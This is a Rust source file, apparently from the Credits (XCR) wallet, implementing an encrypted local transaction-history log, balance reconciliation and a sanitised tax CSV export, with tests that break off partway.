// ============================================================================================== //
//                          ..::-----::..                                                         //
//                    ..::--=============--::..                     CREDITS (XCR)                 //
//              ..::--=========================--::..               ----------------------------- //
//        ..::--=====================================--::..         PEOPLE * PROGRESS * SECURITY  //
//  ..::--==================-------------==================--::..                                 //
// :==================-------------------------==================:  INTEGRITY                     //
// :==============---------------------------------==============:  INNOVATION                    //
// :==========-----------------------------------------==========:  OPPORTUNITY FOR ALL           //
// :=========--------###---------------------###--------=========:                                //
// :=========-------#####-------------------#####-------=========:  SPDX-License-Identifier:      //
// :=========--------#####-----------------#####--------=========:  Apache-2.0                    //
// :=================#####=================#####=================:  Copyright (c) 2026 Credits    //
// :---------======###############################======---------:                                //
// :---------======###############################======---------:  ----------------------------- //
// :---------=======+++++#####+++++++++#####+++++=======---------:  nllv jpap lqxn dwdn uhlr xbci //
// :---------=============#####=======#####=============---------:  rbcv sxal cupc inxn zczz wjjy //
//  :---------========#########################========---------:   zlpn jdzq tmkj ggpe rxjt bwoe //
//  :---------=========#######################=========---------:   lnlk qsyw sbyw jrpd verh sjhs //
//  :----------=============######+######=============----------:   xgdo xgfu                     //
//   :----------=============###########=============----------:    ----------------------------- //
//    :----------=============#########=============----------:                                   //
//     :-----------============#######============-----------:       VALORES * CONNEXIO * AUCTIO  //
//      :-----------============#####============-----------:                                     //
//        :-----------===========###===========-----------:                                       //
//         :------------==========#==========------------:                                        //
//           :-------------===============-------------:                                          //
//             ::---------------=====---------------::                                            //
//                ::-------------------------------::                                             //
//                   ::-------------------------::                                                //
//                       :::---------------:::                                                    //
//                            :::::::::::                                                         //
// ============================================================================================== //

//! AEAD-Encrypted **Local Wallet Activity, Receipt, & Unclaimed Voucher Log** (`XCRHIST1`).
//!
//! Persists a user's sent payments, received/auto-swept stealth payments (with decrypted memos),
//! and minted `xcr://claim#` Bearer Cash Vouchers in an authenticated encrypted local log file
//! (`<wallet>.history`) keyed from `master_seed`, so on-disk history is completely unreadable
//! without unlocking the wallet.

use std::fs;
use std::io;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::time::{SystemTime, UNIX_EPOCH};

use xcr_crypto::chacha20poly1305::open_in_place;
#[cfg(test)]
use xcr_crypto::chacha20poly1305::seal_in_place;
#[cfg(test)]
use xcr_crypto::os_random_fill;
use xcr_crypto::{ct_eq_slice, domain_hash};
use xcr_primitives::Amount;
use xcr_secrets::EncryptedSegmentedLog;

const HISTORY_MAGIC: [u8; 8] = *b"XCRHIST1";
const HISTORY_MAGIC_V2: [u8; 8] = *b"XCRHIST2";
const HISTORY_SEGMENTED_DOMAIN: &str = "XCR.WALLET.HISTORY.SEG.V3";

/// Maximum UTF-8 byte length of a single string field (`kind`, `reference`, `memo`) in an
/// [`ActivityEntry`]. Enforced on both write and read so `save` can never emit an entry `load`
/// rejects.
pub const MAX_HISTORY_STR_BYTES: usize = 4096;

/// Serializes in-process history read-modify-write mutations before acquiring the OS kernel
/// exclusive file lock on `<history_path>.lock`.
static PROCESS_HISTORY_LOCK: Mutex<()> = Mutex::new(());

fn history_lock_path(history_path: &Path) -> PathBuf {
    let mut name = history_path.as_os_str().to_owned();
    name.push(".lock");
    PathBuf::from(name)
}

struct HistoryLockGuard {
    file: fs::File,
}

impl Drop for HistoryLockGuard {
    fn drop(&mut self) {
        let _ = self.file.unlock();
        // Persistent lockfile: never unlink on drop so concurrent lockers always share one inode.
    }
}

fn acquire_history_lock(history_path: &Path) -> io::Result<HistoryLockGuard> {
    let file = xcr_secrets::open_or_create_lock_file(&history_lock_path(history_path))?;
    file.lock()?;
    Ok(HistoryLockGuard { file })
}

fn truncate_utf8(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = max_bytes;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

/// Legacy monolithic entry cap retained for API compatibility; segmented storage
/// (`EncryptedSegmentedLog`, `[S5-E7]`, `[S5-C3]`) preserves unlimited tax/audit history across
/// rolling `4 MiB` owner-only segments without silently draining older records.
pub const MAX_HISTORY_ENTRIES: usize = 10_000;

/// Single wallet activity event displayed in `xcr-cli history` and the Browser Wallet feed.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ActivityEntry {
    pub timestamp_unix: u64,
    /// `"sent"`, `"received"`, `"voucher_out"`, or `"voucher_in"`.
    pub kind: String,
    pub amount: Amount,
    /// Tx ID, one-time stealth address, or `xcr://claim#...` link for recoverable vouchers.
    pub reference: String,
    pub memo: String,
}

/// Encrypted local history log bound to a wallet's 32-byte master seed.
#[derive(Clone, Debug, Default)]
pub struct EncryptedActivityLog {
    entries: Vec<ActivityEntry>,
}

impl EncryptedActivityLog {
    /// Opens the underlying rolling `4 MiB` AEAD-encrypted segmented log for `history_path`.
    pub fn open_segmented_log(
        history_path: &Path,
        master_seed: &[u8; 32],
    ) -> io::Result<EncryptedSegmentedLog> {
        EncryptedSegmentedLog::open(history_path, master_seed, HISTORY_SEGMENTED_DOMAIN)
    }

    fn load_legacy_monolithic_checked(
        history_path: &Path,
        master_seed: &[u8; 32],
    ) -> io::Result<Option<Vec<ActivityEntry>>> {
        let raw = match xcr_secrets::read_owner_only_file(history_path) {
            Ok(bytes) => bytes,
            Err(e) if e.kind() == io::ErrorKind::NotFound => return Ok(None),
            Err(e) => return Err(e),
        };
        let log = Self::decrypt_bytes(&raw, master_seed).ok_or_else(|| {
            io::Error::new(
                io::ErrorKind::InvalidData,
                "activity history failed decryption or integrity check (wrong wallet key or corrupted file)",
            )
        })?;
        Ok(Some(log.entries))
    }

    /// Loads and authenticates `<wallet>.history` (both rolling V3 segmented files and any
    /// unmigrated legacy `XCRHIST1`/`XCRHIST2` file) under `master_seed`.
    ///
    /// Returns `Ok(Self::default())` **only** when neither legacy nor segmented history files
    /// exist yet. Any authentication failure (wrong or duress key), file corruption,
    /// symlink/permission refusal, or I/O error is returned as `Err`, preventing a wrong/duress
    /// unlock from silently treating an existing wallet's history as empty and overwriting it.
    pub fn load_checked(history_path: &Path, master_seed: &[u8; 32]) -> io::Result<Self> {
        let mut entries =
            Self::load_legacy_monolithic_checked(history_path, master_seed)?.unwrap_or_default();
        if EncryptedSegmentedLog::has_segments(history_path) {
            let seg_log = Self::open_segmented_log(history_path, master_seed)?;
            for item in seg_log.iter()? {
                let rec = item?;
                let entry = decode_activity_entry(&rec.payload).ok_or_else(|| {
                    io::Error::new(
                        io::ErrorKind::InvalidData,
                        "corrupted activity entry in segmented history log",
                    )
                })?;
                entries.push(entry);
            }
        }
        Ok(Self { entries })
    }

    /// Reads up to the `limit` most recent authenticated entries in `O(limit)` I/O without
    /// loading the entire multi-year history into memory (`[S5-C3]`).
    pub fn read_tail_checked(
        history_path: &Path,
        master_seed: &[u8; 32],
        limit: usize,
    ) -> io::Result<Vec<ActivityEntry>> {
        if limit == 0 {
            return Ok(Vec::new());
        }
        let mut seg_entries = Vec::new();
        if EncryptedSegmentedLog::has_segments(history_path) {
            let seg_log = Self::open_segmented_log(history_path, master_seed)?;
            for rec in seg_log.read_tail(limit)? {
                let entry = decode_activity_entry(&rec.payload).ok_or_else(|| {
                    io::Error::new(
                        io::ErrorKind::InvalidData,
                        "corrupted activity entry in segmented history log",
                    )
                })?;
                seg_entries.push(entry);
            }
        }
        if seg_entries.len() >= limit {
            return Ok(seg_entries);
        }
        if let Some(mut legacy) = Self::load_legacy_monolithic_checked(history_path, master_seed)? {
            let need = limit - seg_entries.len();
            if legacy.len() > need {
                legacy.drain(0..legacy.len() - need);
            }
            legacy.extend(seg_entries);
            return Ok(legacy);
        }
        Ok(seg_entries)
    }

    /// Counts total authenticated history entries across legacy and segmented storage.
    pub fn total_entries_checked(history_path: &Path, master_seed: &[u8; 32]) -> io::Result<u64> {
        let mut total = Self::load_legacy_monolithic_checked(history_path, master_seed)?
            .map_or(0u64, |v| v.len() as u64);
        if EncryptedSegmentedLog::has_segments(history_path) {
            let seg_log = Self::open_segmented_log(history_path, master_seed)?;
            total = total.saturating_add(seg_log.total_records()?);
        }
        Ok(total)
    }

    /// Best-effort read-only loader returning an empty log when the file is missing or unreadable
    /// under `master_seed`. Prefer [`Self::load_checked`] whenever callers must distinguish an
    /// absent file from a wrong/duress key or corruption.
    pub fn load(history_path: &Path, master_seed: &[u8; 32]) -> Self {
        Self::load_checked(history_path, master_seed).unwrap_or_default()
    }

    fn save_locked(
        &self,
        history_path: &Path,
        master_seed: &[u8; 32],
        _nonce: u64,
    ) -> io::Result<()> {
        let seg_log = Self::open_segmented_log(history_path, master_seed)?;
        let _ = seg_log.compact_with_filter(|_| false)?;
        let mut encoded: Vec<Vec<u8>> = Vec::with_capacity(self.entries.len());
        for entry in &self.entries {
            encoded.push(encode_activity_entry(entry));
        }
        let refs: Vec<&[u8]> = encoded.iter().map(Vec::as_slice).collect();
        let res = seg_log.append_batch(&refs);
        for buf in &mut encoded {
            xcr_secrets::wipe_vec(buf);
        }
        res?;
        // Remove any legacy monolithic file now superseded by segmented storage.
        match fs::remove_file(history_path) {
            Ok(()) => {}
            Err(e) if e.kind() == io::ErrorKind::NotFound => {}
            Err(e) => return Err(e),
        }
        Ok(())
    }

    pub fn save(&self, history_path: &Path, master_seed: &[u8; 32], nonce: u64) -> io::Result<()> {
        let _proc = PROCESS_HISTORY_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let _flock = acquire_history_lock(history_path)?;
        self.save_locked(history_path, master_seed, nonce)
    }

    pub fn record_now(
        &mut self,
        kind: impl Into<String>,
        amount: Amount,
        reference: impl Into<String>,
        memo: impl Into<String>,
    ) {
        self.entries
            .push(make_activity_entry(kind, amount, reference, memo));
    }

    /// Acquires an exclusive OS file lock on `<history_path>.lock`, migrates any legacy
    /// monolithic `XCRHIST1`/`XCRHIST2` file once into rolling `4 MiB` owner-only segments, and
    /// performs an **`O(1)` authenticated AEAD append** of one entry (`[S5-E7]`, `[S5-C3]`).
    ///
    /// Never truncates older tax records at `10,000` entries and never fails above `16 MiB`. If
    /// existing history fails AEAD authentication under `master_seed` (for instance when unlocked
    /// under a duress decoy seed), returns `Err(InvalidData)` and **never** overwrites or
    /// truncates the real wallet's history.
    pub fn try_append_and_persist(
        history_path: &Path,
        master_seed: &[u8; 32],
        kind: impl Into<String>,
        amount: Amount,
        reference: impl Into<String>,
        memo: impl Into<String>,
    ) -> io::Result<()> {
        let _proc = PROCESS_HISTORY_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let _flock = acquire_history_lock(history_path)?;

        // Check & migrate any legacy monolithic file first (refusing wrong/duress keys before
        // creating or touching any segment).
        let legacy = Self::load_legacy_monolithic_checked(history_path, master_seed)?;
        let seg_log = Self::open_segmented_log(history_path, master_seed)?;
        if let Some(legacy_entries) = legacy {
            let mut batch: Vec<Vec<u8>> = Vec::with_capacity(legacy_entries.len());
            for entry in &legacy_entries {
                batch.push(encode_activity_entry(entry));
            }
            let refs: Vec<&[u8]> = batch.iter().map(Vec::as_slice).collect();
            let mig_res = seg_log.append_batch(&refs);
            for buf in &mut batch {
                xcr_secrets::wipe_vec(buf);
            }
            mig_res?;
            match fs::remove_file(history_path) {
                Ok(()) => {}
                Err(e) if e.kind() == io::ErrorKind::NotFound => {}
                Err(e) => return Err(e),
            }
        }

        let new_entry = make_activity_entry(kind, amount, reference, memo);
        let mut encoded = encode_activity_entry(&new_entry);
        let append_res = seg_log.append(&encoded);
        xcr_secrets::wipe_vec(&mut encoded);
        append_res?;
        Ok(())
    }

    /// Appends one entry and atomically re-encrypts `<wallet>.history` on disk.
    ///
    /// Refuses to overwrite an existing history file that fails authentication under `master_seed`
    /// (such as a duress unlock); see [`Self::try_append_and_persist`] to handle errors explicitly.
    pub fn append_and_persist(
        history_path: &Path,
        master_seed: &[u8; 32],
        kind: impl Into<String>,
        amount: Amount,
        reference: impl Into<String>,
        memo: impl Into<String>,
    ) {
        let _ =
            Self::try_append_and_persist(history_path, master_seed, kind, amount, reference, memo);
    }

    pub fn entries(&self) -> &[ActivityEntry] {
        &self.entries
    }

    #[cfg(test)]
    fn encrypt_bytes(&self, master_seed: &[u8; 32], _nonce: u64) -> Vec<u8> {
        let mut pt = Vec::new();
        pt.extend_from_slice(&(self.entries.len() as u32).to_le_bytes());
        for e in &self.entries {
            pt.extend_from_slice(&e.timestamp_unix.to_le_bytes());
            pt.extend_from_slice(&e.amount.bits().to_le_bytes());
            push_str(&mut pt, &e.kind);
            push_str(&mut pt, &e.reference);
            push_str(&mut pt, &e.memo);
        }

        let mut key = domain_hash("XCR.WALLET.HISTORY_KEY.V2", &[master_seed]).0;
        let mut nonce = [0u8; 12];
        os_random_fill(&mut nonce);
        let tag = seal_in_place(&key, &nonce, &HISTORY_MAGIC_V2, &mut pt);
        xcr_secrets::wipe_bytes(&mut key);

        let mut out = Vec::with_capacity(8 + 12 + pt.len() + 16);
        out.extend_from_slice(&HISTORY_MAGIC_V2);
        out.extend_from_slice(&nonce);
        out.extend_from_slice(&pt);
        out.extend_from_slice(&tag);
        xcr_secrets::wipe_vec(&mut pt);
        out
    }

    fn decrypt_bytes(raw: &[u8], master_seed: &[u8; 32]) -> Option<Self> {
        let mut pt = if raw.starts_with(&HISTORY_MAGIC_V2) {
            if raw.len() < 8 + 12 + 4 + 16 {
                return None;
            }
            let nonce: [u8; 12] = raw[8..20].try_into().ok()?;
            let ct_end = raw.len() - 16;
            let tag: [u8; 16] = raw[ct_end..].try_into().ok()?;
            let mut key = domain_hash("XCR.WALLET.HISTORY_KEY.V2", &[master_seed]).0;
            let mut buf = raw[20..ct_end].to_vec();
            let ok = open_in_place(&key, &nonce, &HISTORY_MAGIC_V2, &mut buf, &tag);
            xcr_secrets::wipe_bytes(&mut key);
            if !ok {
                xcr_secrets::wipe_vec(&mut buf);
                return None;
            }
            buf
        } else if raw.starts_with(&HISTORY_MAGIC) {
            if raw.len() < 36 {
                return None;
            }
            let nb = &raw[8..16];
            let ct_end = raw.len() - 16;
            let ct = &raw[16..ct_end];
            let tag = &raw[ct_end..];

            let mut key = domain_hash("XCR.WALLET.HISTORY_KEY.V1", &[master_seed]).0;
            let expected_mac =
                domain_hash("XCR.WALLET.HISTORY_MAC.V1", &[&key, &HISTORY_MAGIC, nb, ct]).0;
            if !ct_eq_slice(tag, &expected_mac[..16]) {
                xcr_secrets::wipe_bytes(&mut key);
                return None;
            }

            let mut buf = vec![0u8; ct.len()];
            for (blk_idx, chunk) in ct.chunks(32).enumerate() {
                let blk = (blk_idx as u64).to_le_bytes();
                let mut ks = domain_hash("XCR.WALLET.HISTORY_KS.V1", &[&key, nb, &blk]).0;
                let base = blk_idx * 32;
                for (i, &b) in chunk.iter().enumerate() {
                    buf[base + i] = b ^ ks[i];
                }
                xcr_secrets::wipe_bytes(&mut ks);
            }
            xcr_secrets::wipe_bytes(&mut key);
            buf
        } else {
            return None;
        };

        let parsed = (|| {
            let mut pos = 0usize;
            let count = take_u32(&pt, &mut pos)?.min(MAX_HISTORY_ENTRIES as u32) as usize;
            let mut entries = Vec::with_capacity(count);
            for _ in 0..count {
                let timestamp_unix = take_u64(&pt, &mut pos)?;
                let amount = Amount::from_bits(take_u128(&pt, &mut pos)?);
                let kind = take_str(&pt, &mut pos)?;
                let reference = take_str(&pt, &mut pos)?;
                let memo = take_str(&pt, &mut pos)?;
                entries.push(ActivityEntry {
                    timestamp_unix,
                    kind,
                    amount,
                    reference,
                    memo,
                });
            }
            Some(Self { entries })
        })();
        xcr_secrets::wipe_vec(&mut pt);
        parsed
    }
}

/// Kind of an entry for money this wallet sent.
pub const KIND_SENT: &str = "sent";
/// Kind of an entry for money that arrived: a payment, a reward, the proceeds of a trade.
pub const KIND_RECEIVED: &str = "received";
/// Kind of an entry for money that left without a payment from this app: network fees, or a
/// payment made from another device that holds the same wallet.
pub const KIND_FEE_OR_OTHER: &str = "fee_or_other";
/// Kind of an entry for money moved into this wallet's own private (shielded) balance.
pub const KIND_TO_PRIVATE: &str = "to_private_balance";
/// Kind of an entry for money moved to the same person's new wallet, when replacing a seed made by an
/// earlier build (`crate::seed_version`). A transfer between your own wallets, not a payment.
pub const KIND_MOVED_OUT: &str = "moved_to_new_wallet";
/// Kind of an entry for money that arrived from the same person's old wallet ([`KIND_MOVED_OUT`]).
pub const KIND_MOVED_IN: &str = "moved_from_old_wallet";

/// The history kind for a private payment this wallet collected: an own transfer if it carries
/// [`crate::MOVE_TO_NEW_WALLET_MEMO`], otherwise money received.
#[must_use]
pub fn kind_for_private_payment(memo: Option<&str>) -> &'static str {
    if memo.is_some_and(|m| m.trim() == crate::MOVE_TO_NEW_WALLET_MEMO) {
        KIND_MOVED_IN
    } else {
        KIND_RECEIVED
    }
}

/// How an entry of `kind` moves the account balance: its CSV direction and sign (+1, -1 or 0).
fn flow(kind: &str) -> (&'static str, i8) {
    match kind {
        KIND_SENT | "voucher_out" | KIND_FEE_OR_OTHER => ("out", -1),
        KIND_RECEIVED | "voucher_in" => ("in", 1),
        KIND_TO_PRIVATE | KIND_MOVED_OUT => ("own", -1),
        KIND_MOVED_IN => ("own", 1),
        _ => ("", 0),
    }
}

/// Balance readings in a row that may pass before an action's expected change is given up on.
const MAX_WAITS_FOR_PENDING: u32 = 10;

/// Keeps a wallet's encrypted history in step with its account balance, so every change to the
/// balance is written down exactly once and the history adds up to the real balance.
///
/// The app calls [`record`](Self::record) for what it does itself (a send, a private payment it
/// swept in), and [`observe`](Self::observe) with each balance reading. Whatever a reading shows
/// that the recorded entries don't explain is written too: a rise as [`KIND_RECEIVED`] (incoming
/// payments, mining rewards, trades), a fall as [`KIND_FEE_OR_OTHER`]. The last balance seen is
/// kept beside the history, so money that arrives while the app is closed is still recorded.
#[derive(Debug)]
pub struct AccountBook {
    history_path: PathBuf,
    last_balance: Option<Amount>,
    /// Net change, in bits, of the entries recorded since the last reading that moved.
    expected: i128,
    waits: u32,
}

impl AccountBook {
    pub fn open(history_path: impl Into<PathBuf>) -> Self {
        let history_path = history_path.into();
        let last_balance =
            xcr_secrets::read_owner_only_file_capped(&Self::baseline_path(&history_path), 128)
                .ok()
                .and_then(|b| String::from_utf8(b).ok())
                .and_then(|s| s.trim().parse::<u128>().ok())
                .map(Amount::from_bits);
        Self {
            history_path,
            last_balance,
            expected: 0,
            waits: 0,
        }
    }

    fn baseline_path(history_path: &Path) -> PathBuf {
        history_path.with_extension("balance")
    }

    pub fn history_path(&self) -> &Path {
        &self.history_path
    }

    /// The wallet's history, decrypted.
    pub fn entries(&self, master_seed: &[u8; 32]) -> Vec<ActivityEntry> {
        EncryptedActivityLog::load(&self.history_path, master_seed)
            .entries()
            .to_vec()
    }

    /// Writes down something this wallet did, and expects its effect on the next reading.
    pub fn record(
        &mut self,
        master_seed: &[u8; 32],
        kind: &str,
        amount: Amount,
        reference: impl Into<String>,
        memo: impl Into<String>,
    ) {
        EncryptedActivityLog::append_and_persist(
            &self.history_path,
            master_seed,
            kind,
            amount,
            reference,
            memo,
        );
        let delta = i128::try_from(amount.bits()).unwrap_or(i128::MAX);
        self.expected = self
            .expected
            .saturating_add(i128::from(flow(kind).1).saturating_mul(delta));
    }

    /// A fresh account balance. Writes down any change the recorded entries don't explain, and
    /// returns what it wrote (its kind and amount), so the app can raise an alert.
    pub fn observe(
        &mut self,
        master_seed: &[u8; 32],
        balance: Amount,
    ) -> Option<(&'static str, Amount)> {
        let Some(last) = self.last_balance else {
            // First reading for this wallet here: start counting from now.
            self.expected = 0;
            self.set_baseline(balance);
            return None;
        };
        if balance == last {
            // Nothing moved. A recorded action may simply not show in this reading yet.
            if self.expected == 0 {
                return None;
            }
            self.waits += 1;
            if self.waits < MAX_WAITS_FOR_PENDING {
                return None;
            }
        }
        let residual = i128::try_from(balance.bits())
            .unwrap_or(i128::MAX)
            .saturating_sub(i128::try_from(last.bits()).unwrap_or(i128::MAX))
            .saturating_sub(self.expected);
        let bits = |r: i128| Amount::from_bits(r.unsigned_abs());
        let mut wrote = None;
        if residual > 0 {
            EncryptedActivityLog::append_and_persist(
                &self.history_path,
                master_seed,
                KIND_RECEIVED,
                bits(residual),
                "Incoming payment or reward",
                "",
            );
            wrote = Some((KIND_RECEIVED, bits(residual)));
        } else if residual < 0 {
            EncryptedActivityLog::append_and_persist(
                &self.history_path,
                master_seed,
                KIND_FEE_OR_OTHER,
                bits(residual),
                "Network fee, or a payment made elsewhere",
                "",
            );
            wrote = Some((KIND_FEE_OR_OTHER, bits(residual)));
        }
        self.expected = 0;
        self.set_baseline(balance);
        wrote
    }

    fn set_baseline(&mut self, balance: Amount) {
        self.waits = 0;
        if self.last_balance == Some(balance) {
            return;
        }
        self.last_balance = Some(balance);
        let path = Self::baseline_path(&self.history_path);
        let _ = xcr_secrets::write_owner_only_file(&path, balance.bits().to_string().as_bytes());
    }
}

/// A spreadsheet-ready CSV of `entries` for tax records, optionally limited to one UTC calendar
/// `year`. Money out is negative. Built on the device from the decrypted log: nothing is sent
/// anywhere.
pub fn tax_csv(entries: &[ActivityEntry], year: Option<i64>) -> String {
    let mut out = String::from("Date (UTC),Type,Direction,Amount (XCR),Reference,Memo\r\n");
    for e in entries {
        let (y, mo, d, h, mi, s) = utc_from_unix(e.timestamp_unix);
        if year.is_some_and(|want| want != y) {
            continue;
        }
        let (direction, sign) = flow(&e.kind);
        let sign = if sign < 0 { "-" } else { "" };
        out.push_str(&format!(
            "{y:04}-{mo:02}-{d:02} {h:02}:{mi:02}:{s:02},{},{direction},{sign}{},{},{}\r\n",
            csv_field(&e.kind),
            e.amount.to_decimal_string(),
            csv_field(exported_reference(&e.reference)),
            csv_field(&e.memo),
        ));
    }
    out
}

/// A reference that is safe to copy out of the wallet. A cash link's reference is the link
/// itself (`xcr://claim#<secret>`), which spends the money while it is unclaimed, so an export
/// names it instead of copying it.
fn exported_reference(reference: &str) -> &str {
    if reference.to_ascii_lowercase().contains("claim#") {
        "Cash link"
    } else {
        reference
    }
}

/// Quotes a CSV field when it needs it (RFC 4180), and defuses text a spreadsheet would run as
/// a formula, since memos come from other people. Spreadsheets skip leading blanks before
/// deciding a cell is a formula, so the check looks past them (XCR-25).
fn csv_field(s: &str) -> String {
    let first = s
        .trim_start_matches(|c: char| c.is_whitespace() || c == '\u{feff}')
        .chars()
        .next();
    let formula = matches!(
        first,
        Some('=' | '+' | '-' | '@' | '\u{ff1d}' | '\u{ff0b}' | '\u{ff0d}' | '\u{ff20}')
    );
    let s = if formula || s.starts_with(['\t', '\r', '\n']) {
        format!("'{s}")
    } else {
        s.to_string()
    };
    if s.contains([',', '"', '\n', '\r']) {
        format!("\"{}\"", s.replace('"', "\"\""))
    } else {
        s
    }
}

/// The current calendar year in UTC, for default tax-export choices.
pub fn current_utc_year() -> i64 {
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    utc_from_unix(now).0
}

/// `2026-12-01 14:05 UTC` for a Unix time, for expiry dates and the like.
pub fn format_utc_minute(t: u64) -> String {
    let (y, mo, d, h, mi, _) = utc_from_unix(t);
    format!("{y:04}-{mo:02}-{d:02} {h:02}:{mi:02} UTC")
}

/// A Unix time as a plain UTC date, `YYYY-MM-DD`, for lists in the apps.
pub fn utc_date_string(t: u64) -> String {
    let (y, m, d, ..) = utc_from_unix(t);
    format!("{y:04}-{m:02}-{d:02}")
}
/// (year, month, day, hour, minute, second) in UTC for a Unix time.
fn utc_from_unix(t: u64) -> (i64, u32, u32, u32, u32, u32) {
    let days = (t / 86_400) as i64;
    let secs = (t % 86_400) as u32;
    // Howard Hinnant's days-to-civil algorithm.
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z.rem_euclid(146_097);
    let yoe = (doe - doe / 1_460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    let y = yoe + era * 400 + i64::from(m <= 2);
    (y, m, d, secs / 3_600, secs / 60 % 60, secs % 60)
}

fn make_activity_entry(
    kind: impl Into<String>,
    amount: Amount,
    reference: impl Into<String>,
    memo: impl Into<String>,
) -> ActivityEntry {
    let ts = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let kind_s = kind.into();
    let ref_s = reference.into();
    let memo_s = memo.into();
    ActivityEntry {
        timestamp_unix: ts,
        kind: truncate_utf8(&kind_s, MAX_HISTORY_STR_BYTES).to_owned(),
        amount,
        reference: truncate_utf8(&ref_s, MAX_HISTORY_STR_BYTES).to_owned(),
        memo: truncate_utf8(&memo_s, MAX_HISTORY_STR_BYTES).to_owned(),
    }
}

fn encode_activity_entry(e: &ActivityEntry) -> Vec<u8> {
    let mut pt = Vec::with_capacity(24 + e.kind.len() + e.reference.len() + e.memo.len() + 12);
    pt.extend_from_slice(&e.timestamp_unix.to_le_bytes());
    pt.extend_from_slice(&e.amount.bits().to_le_bytes());
    push_str(&mut pt, &e.kind);
    push_str(&mut pt, &e.reference);
    push_str(&mut pt, &e.memo);
    pt
}

fn decode_activity_entry(bytes: &[u8]) -> Option<ActivityEntry> {
    let mut pos = 0usize;
    let timestamp_unix = take_u64(bytes, &mut pos)?;
    let amount = Amount::from_bits(take_u128(bytes, &mut pos)?);
    let kind = take_str(bytes, &mut pos)?;
    let reference = take_str(bytes, &mut pos)?;
    let memo = take_str(bytes, &mut pos)?;
    if pos != bytes.len() {
        return None;
    }
    Some(ActivityEntry {
        timestamp_unix,
        kind,
        amount,
        reference,
        memo,
    })
}

fn push_str(out: &mut Vec<u8>, s: &str) {
    let capped = truncate_utf8(s, MAX_HISTORY_STR_BYTES);
    let b = capped.as_bytes();
    out.extend_from_slice(&(b.len() as u32).to_le_bytes());
    out.extend_from_slice(b);
}

fn take_u32(bytes: &[u8], pos: &mut usize) -> Option<u32> {
    let s = bytes.get(*pos..*pos + 4)?;
    *pos += 4;
    Some(u32::from_le_bytes(s.try_into().ok()?))
}

fn take_u64(bytes: &[u8], pos: &mut usize) -> Option<u64> {
    let s = bytes.get(*pos..*pos + 8)?;
    *pos += 8;
    Some(u64::from_le_bytes(s.try_into().ok()?))
}

fn take_u128(bytes: &[u8], pos: &mut usize) -> Option<u128> {
    let s = bytes.get(*pos..*pos + 16)?;
    *pos += 16;
    Some(u128::from_le_bytes(s.try_into().ok()?))
}

fn take_str(bytes: &[u8], pos: &mut usize) -> Option<String> {
    let len = take_u32(bytes, pos)? as usize;
    if len > MAX_HISTORY_STR_BYTES {
        return None;
    }
    let s = bytes.get(*pos..*pos + len)?;
    *pos += len;
    String::from_utf8(s.to_vec()).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn aead_encrypted_activity_history_roundtrip_and_wrong_seed_isolation() {
        let seed = [0x22; 32];
        let mut log = EncryptedActivityLog::default();
        log.record_now(
            "sent",
            Amount::from_chips(495).unwrap(),
            "tx_abc123",
            "POS-108: Flat White",
        );
        log.record_now(
            "voucher_out",
            Amount::from_credits(5).unwrap(),
            "xcr://claim#deadbeef",
            "Birthday Gift",
        );

        let ct = log.encrypt_bytes(&seed, 99);
        // Plaintext memo must NOT appear in on-disk encrypted bytes:
        assert!(!String::from_utf8_lossy(&ct).contains("Flat White"));
        // Wrong seed fails MAC and returns None:
        assert!(EncryptedActivityLog::decrypt_bytes(&ct, &[0x33; 32]).is_none());
        // Matching seed recovers exact history:
        let dec = EncryptedActivityLog::decrypt_bytes(&ct, &seed).unwrap();
        assert_eq!(dec.entries(), log.entries());
    }

    fn entry(ts: u64, kind: &str, bits: u128, reference: &str, memo: &str) -> ActivityEntry {
        ActivityEntry {
            timestamp_unix: ts,
            kind: kind.into(),
            amount: Amount::from_bits(bits),
            reference: reference.into(),
            memo: memo.into(),
        }
    }

    #[test]
    fn utc_dates_are_right_either_side_of_leap_days_and_years() {
        assert_eq!(utc_from_unix(0), (1970, 1, 1, 0, 0, 0));
        assert_eq!(utc_from_unix(951_782_400), (2000, 2, 29, 0, 0, 0));
        assert_eq!(utc_from_unix(1_798_761_599), (2026, 12, 31, 23, 59, 59));
        assert_eq!(utc_from_unix(1_798_761_600), (2027, 1, 1, 0, 0, 0));
        assert_eq!(utc_from_unix(4_107_542_400), (2100, 3, 1, 0, 0, 0));
    }

    #[test]
    fn tax_csv_signs_money_out_and_filters_by_year() {
        let entries = [
            entry(
                1_798_761_599,
                "received",
                25_000_000_000_000,
                "address:aa",
                "practice coins",
            ),
            entry(
                1_798_761_600,
                "sent",
                1_250_000_000_000,
                "tx_01",
                "Flat White",
            ),
            entry(
                1_798_800_000,
                "voucher_in",
                500_000_000_000,
                "xcr://claim#ab",
                "",
            ),
        ];
        let all = tax_csv(&entries, None);
        assert_eq!(
            all,
            "Date (UTC),Type,Direction,Amount (XCR),Reference,Memo\r\n\
             2026-12-31 23:59:59,received,in,25.000000000000,address:aa,practice coins\r\n\
             2027-01-01 00:00:00,sent,out,-1.250000000000,tx_01,Flat White\r\n\
             2027-01-01 10:40:00,voucher_in,in,0.500000000000,Cash link,\r\n"
        );
        let y2027 = tax_csv(&entries, Some(2027));
        assert_eq!(y2027.lines().count(), 3);
        assert!(!y2027.contains("practice coins"));
    }

    #[test]
    fn tax_csv_never_copies_a_cash_link() {
        let secret = "ab".repeat(32);
        let entries = vec![ActivityEntry {
            timestamp_unix: 1_767_225_600,
            kind: KIND_SENT.to_string(),
            amount: Amount::from_bits(5),
            reference: format!("XCR://Claim#{secret}?chips=5"),
            memo: String::from("gift"),
        }];
        let csv = tax_csv(&entries, None);
        assert!(!csv.contains(&secret), "{csv}");
